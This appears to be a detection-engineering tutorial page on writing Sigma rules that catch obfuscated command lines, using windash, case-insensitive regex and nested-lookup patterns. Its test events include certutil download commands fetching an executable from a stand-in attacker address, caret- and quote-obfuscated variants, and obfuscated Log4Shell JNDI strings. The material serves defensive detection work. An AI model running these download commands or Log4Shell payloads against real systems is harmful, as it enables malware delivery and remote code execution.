---
icon: hunt
title: Command-line obfuscation
description: Match command-line switches and program names that attackers disguise.
badges: ["windash", "re", "filters"]
---

Most detection rules for living-off-the-land binaries look for a program name and a switch on the command line, such as `certutil` with `-urlcache`. Attackers know this, so they change how the command is written without changing what it does. Windows programs parse their own arguments, and many accept the same switch in several spellings. The command shell adds its own escape characters on top. A rule that matches one spelling misses the others.

This page works through the two families of tricks that break the most rules. Switch substitution, where `-urlcache` becomes `/urlcache` or uses a Unicode dash, is covered by Sigma's `windash` modifier. Shell escaping, where `cmd.exe` accepts carets and quotes inside a word, needs a regular expression. The same idea then catches the nested lookups that hid Log4Shell exploits in 2021.

## Why switches have many spellings

On Linux, the shell splits a command line into arguments before the program starts. Windows does not. A Windows process receives its command line as one string, and each program decides for itself how to split it and which characters introduce a switch. Many Microsoft tools accept both `-` and `/`, and some also accept Unicode characters that look like a hyphen.

[Wietze Beukema's research](https://wietze.github.io/blog/windows-command-line-obfuscation) tested this across the built-in Windows binaries and found many that accept these substitutes. Sigma's `windash` modifier expands a value into every combination of the five characters below, so a rule written with a hyphen also matches the others.

| Character | Code point | Example |
| --- | --- | --- |
| Hyphen-minus | U+002D | `certutil -urlcache` |
| Slash | U+002F | `certutil /urlcache` |
| En dash | U+2013 | `certutil –urlcache` |
| Em dash | U+2014 | `certutil —urlcache` |
| Horizontal bar | U+2015 | `certutil ―urlcache` |

The process creation event records the command line exactly as the program received it. A rule that searches for `-urlcache` therefore misses every other row in the table, even though `certutil.exe` does the same thing for all of them.

## The naive rule

The rule below looks for `certutil.exe` downloading a file, which is [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) and one of the most common uses of `certutil` by attackers. It is a simplified version of the SigmaHQ rule [Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml). Four of the test events are the same download written with a different switch character, and the fifth is an administrator inspecting a certificate.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-13"
title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "hyphen", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "slash", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "en dash", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "horizontal bar", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "certificate dump", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"}
]
```

Only the hyphen and the harmless dump behave as expected. Before reading on, try to fix the rule in the editor above so that all five events pass. The fix is a single modifier on the `CommandLine` field in `selection_cli`.

## The `windash` modifier

Adding `windash` to the field, as `CommandLine|windash|contains`, makes the converter write each value once per switch character. Two values become ten patterns, and every spelling from the table is covered. The order of modifiers matters only in that `windash` must transform the value before `contains` wraps it in wildcards, which is why it comes first.

This rule also needs an exclusion. A software deployment agent on these hosts uses `certutil -urlcache` to fetch installers from an internal server, and the team wants those runs out of the queue. Filtering on the internal URL would be the obvious choice, but the URL is something an attacker writes, and the last test event shows an attacker who adds the internal host name to their own command. The parent process is the better key, because an attacker would have to run their command as the deployment agent to inherit the exclusion.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-13"
title: Certutil downloads a file
id: 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|windash|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "hyphen", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "slash", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "en dash", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "horizontal bar", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "certificate dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"},
  {"_expect": false, "_note": "deployment agent", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Program Files\\Contoso\\Deploy\\deploy-agent.exe", "CommandLine": "certutil.exe -urlcache -f http://deploy.contoso.com/pkg/agent-update.msi C:\\ProgramData\\Contoso\\agent-update.msi"},
  {"_expect": true, "_note": "internal host decoy", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /f http://203.0.113.7/p.exe?deploy.contoso.com C:\\Users\\Public\\p.exe"}
]
```
```yaml filter focus="6-10"
title: Contoso deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e # Certutil downloads a file
  selection:
    ParentImage: 'C:\Program Files\Contoso\Deploy\deploy-agent.exe'
  condition: not selection
```

All seven events now behave as expected. Look at the converted query to see the ten switch patterns, and open the filter tab to see the exclusion it adds. The filter compares the full parent path rather than using `endswith`, because a program called `deploy-agent.exe` in a user's download folder should not inherit the exclusion. Writing to `C:\Program Files` requires administrator rights, which is a much higher bar than renaming a file.

> [!TIP] Write rules with a hyphen and `windash`
> Make `windash` a habit for any switch on a Windows command line, even for programs you believe only accept one form. The cost is a few extra patterns per value, and the alternative is a rule that a single character defeats. SigmaHQ applies it across its `certutil` rules, for example [File Encoded To Base64 Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_encode.yml) and [File Decoded From Base64/Hex Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_decode.yml).

## Carets and quotes in cmd.exe

The second family of tricks belongs to the command shell rather than to the program. In `cmd.exe`, the caret `^` is an escape character, and cmd removes it before it runs the command, so `c^e^r^t^u^t^i^l` runs `certutil`. Double quotes behave in a similar way: `"cer"tutil` still finds `certutil.exe`. Daniel Bohannon catalogued these techniques, and many more, in his [DOSfuscation research](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques).

These characters show up in the `cmd.exe` process event, whose command line is exactly what the attacker typed or what a malicious document passed to it. Because cmd removes the carets before it starts the program, a rule on the `certutil.exe` event does not see them. That makes the `cmd.exe` event the place to look for the obfuscation itself. The rule below tries to find `cmd.exe` starting `certutil` with a plain `contains`.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-11"
title: Cmd starts certutil
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|contains: 'certutil'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "plain", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "carets", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "quotes", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "mixed", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "certificate copy", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

The plain command and the certificate copy behave as expected, and the three obfuscated commands slip through. Listing the variants with `contains` does not scale. A caret can sit between any two letters, or not, so `certutil` alone has 128 caret patterns before quotes are considered. The SigmaHQ rule [Potential Commandline Obfuscation Using Escape Characters](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_cli_obfuscation_escape_char.yml) takes the listing approach for `http`, and it only catches the fully escaped forms `h^t^t^p` and `h"t"t"p`.

> [!FIELD] FireEye, 2018
> Bohannon's [DOSfuscation write-up](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques) observed that determined attackers add small amounts of obfuscation to payloads that were already detected, to break rigid rules. His Invoke-DOSfuscation framework generates thousands of obfuscated sample commands, which makes it a good source of test events for a rule like this one.

Before reading on, try to replace `contains` with a regular expression that allows any number of carets or quotes between the letters of `certutil`. Sigma's `re` modifier takes the pattern, and adding `|i` after it makes the match case-insensitive.

## Regular expressions with `re`

The pattern `c[\^"]*e[\^"]*r[\^"]*t[\^"]*u[\^"]*t[\^"]*i[\^"]*l` reads as the letters of `certutil`, each followed by zero or more carets or quotes. The `i` sub-modifier makes it ignore case.

> [!WARNING] `re` is case-sensitive by default
> Every other string match in Sigma ignores case, but a regular expression does not. Without `|i`, the pattern above misses `C^eR"tU"t^iL`, and nothing in the converted query warns you.

```sigma live targets="splunk,esql,kusto@microsoft_xdr,eql,lucene" focus="10-11"
title: Cmd starts certutil, obfuscated or not
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|re|i: 'c[\^"]*e[\^"]*r[\^"]*t[\^"]*u[\^"]*t[\^"]*i[\^"]*l'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "plain", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "carets", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "quotes", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "mixed", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "certificate copy", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

All five events behave as expected. Keep the `Image` selection next to the regular expression. It is a cheap, exact condition that most SIEMs can answer from an index, and it means the expensive regular expression only runs on `cmd.exe` events instead of on every process start in the environment.

## What `re` costs on each backend

A regular expression converts to a different query on each backend, and the differences affect both speed and correctness. Switch the target in the example above and compare. The table summarises what this converter produced.

| Backend | How the pattern is applied | What to watch |
| --- | --- | --- |
| Splunk | A `\| regex` command after the base search | The base search must narrow the events first, or `regex` scans everything in the time range. |
| ES\|QL | `rlike` with `.*(...).*` around the pattern, and `(?i)` turned into `[cC]` classes | `rlike` must match the whole value, so the converter adds the wildcards for you. |
| Lucene | `/.*(...).*/` on the field | A leading `.*` is one of the slowest queries in Elasticsearch, and on an analysed text field it matches single terms rather than the whole value. |
| EQL | `regex~`, the case-insensitive operator | Same leading-wildcard cost as Lucene. |
| KQL | `matches regex` with `(?i)` | Kusto uses RE2, which has no lookarounds or backreferences. |

Two rules follow from this. First, use `re` only when wildcards cannot express the pattern, and always pair it with an exact condition on another field. Second, keep to the subset of regular expression syntax that the [Sigma specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md) allows: character classes, alternation, grouping, anchors and quantifiers. Lookarounds and backreferences convert without complaint for some backends and fail at search time on others.

## Nested lookups in Log4Shell

The same problem appeared far from `cmd.exe` in December 2021. [Log4Shell (CVE-2021-44228)](https://nvd.nist.gov/vuln/detail/CVE-2021-44228) let anyone run code on a server by getting a string such as `${jndi:ldap://...}` into a Java application's log, often through the `User-Agent` header. Log4j evaluates lookups inside lookups, so `${lower:j}` turns into `j` before the outer lookup runs. Within days, scanners were sending `${${lower:j}ndi:` and other variants that a rule for `${jndi:` never sees.

> [!FIELD] Microsoft, 2021
> Microsoft's [Log4j guidance](https://www.microsoft.com/en-us/security/blog/2021/12/11/guidance-for-preventing-detecting-and-hunting-for-cve-2021-44228-log4j-2-exploitation/) reported exploit strings that used `lower` and `upper` lookups and more complex obfuscation, all aimed at string-matching detections. The strings arrived in user agents, application and account names, and email headers, so a single web server rule covered only part of the attack surface.

The rule below looks for the literal lookup in the user agent of web server logs. Four test events are exploit attempts and the fifth is an ordinary browser.

```sigma live targets="splunk,esql" focus="5-6"
title: Log4Shell lookup in the user agent
logsource:
  category: webserver
detection:
  selection:
    cs-user-agent|contains: '${jndi:'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "plain", "cs-user-agent": "${jndi:ldap://203.0.113.7:1389/a}"},
  {"_expect": true, "_note": "lower lookup", "cs-user-agent": "${${lower:j}ndi:ldap://203.0.113.7:1389/a}"},
  {"_expect": true, "_note": "default values", "cs-user-agent": "${${::-j}${::-n}${::-d}${::-i}:rmi://203.0.113.7/a}"},
  {"_expect": true, "_note": "env default", "cs-user-agent": "${${env:BARFOO:-j}ndi${env:BARFOO:-:}ldap://203.0.113.7/a}"},
  {"_expect": false, "_note": "browser", "cs-user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)"}
]
```

Only the plain lookup and the browser behave as expected. Before reading on, try to add a second selection that catches any lookup nested inside another, whatever the inner lookup says.

> [!FIELD] SigmaHQ, 2021
> Florian Roth's [Log4j RCE CVE-2021-44228 Generic](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2021/Exploits/CVE-2021-44228/web_cve_2021_44228_log4j.yml) rule was written on 10 December 2021 and now lists 23 keywords, from the lower, upper and default-value forms in these test events to several URL-encoded ones. The list was revised as new variants appeared, which is the cost of enumerating them.

A nested lookup is a `${` followed by another `${` before the first one closes. The pattern `\$\{[^}]*\$\{` says exactly that, and it does not depend on which lookup the attacker picks. Keeping the literal `${jndi:` as a second selection still catches the plain form, which has no nesting.

```sigma live targets="splunk,esql" focus="5-9"
title: Log4Shell lookup in the user agent
logsource:
  category: webserver
detection:
  selection_plain:
    cs-user-agent|contains: '${jndi:'
  selection_nested:
    cs-user-agent|re: '\$\{[^}]*\$\{'
  condition: 1 of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "plain", "cs-user-agent": "${jndi:ldap://203.0.113.7:1389/a}"},
  {"_expect": true, "_note": "lower lookup", "cs-user-agent": "${${lower:j}ndi:ldap://203.0.113.7:1389/a}"},
  {"_expect": true, "_note": "default values", "cs-user-agent": "${${::-j}${::-n}${::-d}${::-i}:rmi://203.0.113.7/a}"},
  {"_expect": true, "_note": "env default", "cs-user-agent": "${${env:BARFOO:-j}ndi${env:BARFOO:-:}ldap://203.0.113.7/a}"},
  {"_expect": false, "_note": "browser", "cs-user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)"}
]
```

All five events behave as expected. The exploit string can arrive in any logged field, so once the rule is quiet on your traffic, extend both selections to `cs-uri-query` and `cs-referer`.

> [!WARNING] Encoded lookups bypass both selections
> Web server logs often keep the request URL-encoded, so `%24%7Bjndi:` never contains `${`. The SigmaHQ rule lists several encoded forms for this reason. Check whether your web server or proxy decodes the field before it is indexed, and add the encoded forms if it does not.

## What these modifiers cannot catch

`windash` and a caret-tolerant regular expression close the two most common gaps, but they do not end the game. Beukema's research and his [ArgFuscator](https://github.com/wietze/windows-command-line-obfuscation) tooling also document shorthand switches, such as `powershell /encod` for `-EncodedCommand`, quotes inserted inside an argument that the program itself removes, and invisible Unicode characters that some programs skip. Each technique works for some programs and not others, and a rule that tries to enumerate all of them becomes unreadable.

The practical answer is to stop relying on the command line alone. A command-line rule is a good first layer because it is cheap and specific, but each risky tool should also have a rule on what it does. For `certutil`, SigmaHQ's [Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml) fires on the network connection itself, which no amount of switch obfuscation hides. The [renamed binaries](/docs/deeper/renamed) and [network egress](/docs/deeper/egress) pages cover the other layers.

## Why keep it in Sigma

The final download rule is 16 lines, and every line reads as intent: this program, these switches, any dash. The [Splunk](/docs/splunk) query it becomes lists ten switch patterns, and the regular expression rule turns into five different dialects across five backends. Keeping the rule in Sigma means the permutations are generated rather than typed, so nobody can add `-verifyctl` with four of its five dash forms. The exclusion lives in a filter that a reviewer can find, and the test events above, including the decoy, travel with the rule into code review.

## References

- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [Wietze Beukema: Windows command-line obfuscation](https://wietze.github.io/blog/windows-command-line-obfuscation)
- [windows-command-line-obfuscation on GitHub](https://github.com/wietze/windows-command-line-obfuscation)
- [Daniel Bohannon: DOSfuscation](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques)
- [Microsoft: Guidance for CVE-2021-44228 Log4j 2 exploitation](https://www.microsoft.com/en-us/security/blog/2021/12/11/guidance-for-preventing-detecting-and-hunting-for-cve-2021-44228-log4j-2-exploitation/)
- [SigmaHQ: Log4j RCE CVE-2021-44228 Generic](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2021/Exploits/CVE-2021-44228/web_cve_2021_44228_log4j.yml)
- [NVD: CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [SigmaHQ: Potential Dosfuscation Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_cmd_dosfuscation.yml)
- [ATT&CK T1027.010: Command Obfuscation](https://attack.mitre.org/techniques/T1027/010/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
